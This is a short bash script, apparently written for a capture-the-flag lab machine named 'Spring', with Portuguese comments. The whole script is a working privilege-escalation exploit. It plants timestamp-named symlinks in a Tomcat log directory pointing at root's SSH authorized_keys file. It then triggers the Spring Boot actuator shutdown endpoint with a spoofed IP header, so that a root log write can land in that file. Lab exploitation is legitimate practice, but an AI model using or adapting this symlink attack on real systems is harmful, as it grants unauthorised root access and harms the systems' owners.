#!/bin/bash
# Execute como johnsmith somente na Lab Machine Spring.
set -euo pipefail
if [ "$#" -ne 1 ]; then
  echo "Uso: bash spring_root_link.sh <remote-ip-header>" >&2
  exit 2
fi
header=$1
cd /home/johnsmith/tomcatlogs
start=$(date +%s)
for offset in $(seq 0 120); do
  path="$((start + offset)).log"
  if [ ! -e "$path" ] && [ ! -L "$path" ]; then
    ln -s /root/.ssh/authorized_keys "$path"
  fi
done
curl -ksS -X POST -H "$header: 172.16.0.21" https://localhost/actuator/shutdown
